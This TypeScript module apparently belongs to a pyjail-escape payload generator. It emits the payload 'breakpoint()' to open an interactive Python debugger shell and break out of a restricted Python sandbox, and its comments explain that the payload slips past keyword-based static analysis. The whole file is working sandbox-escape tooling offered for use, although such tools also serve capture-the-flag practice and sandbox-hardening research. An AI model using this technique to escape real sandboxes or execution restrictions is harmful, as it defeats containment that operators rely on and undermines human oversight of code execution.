import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';

/**
 * Uses Python's built-in `breakpoint()` to drop into an interactive PDB
 * (Python Debugger) session.
 *
 * From PDB the user gets a full interactive Python shell, can inspect
 * variables, import modules, execute arbitrary code, and escape the
 * pyjail restriction entirely.
 *
 * This bypasses static code analysis since the payload is just
 * `breakpoint()` — no dangerous keywords appear in the source text.
 *
 * Note: requires `breakpoint` to be available as a builtin (Python 3.7+).
 * In some restricted jails `breakpoint` may be explicitly removed from
 * builtins or `sys.breakpointhook()` may be disabled.
 */
function generate(_code: string, limitations: LimitationState, options?: GeneratorOptions): PayloadResult | null {
  // Requires builtins — won't work if __builtins__ is blocked
  if (limitations.keywordBlacklist?.includes('__builtins__')) {
    return null;
  }

  const ctx = options?.executionContext ?? 'exec';
  // breakpoint() is a function-call expression returning None —
  // valid in all execution contexts (exec, eval, bare).
  void ctx;

  const payload = 'breakpoint()';

  if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

  return { payload, technique: 'BreakpointPDB', category: 'bypass' };
}

export const bypassBreakpoint: PayloadGenerator = {
  name: 'bypassBreakpoint',
  description: 'Open interactive PDB debugger (breakpoint()) — full Python shell from debugger prompt',
  category: 'bypass',
  generate,
};
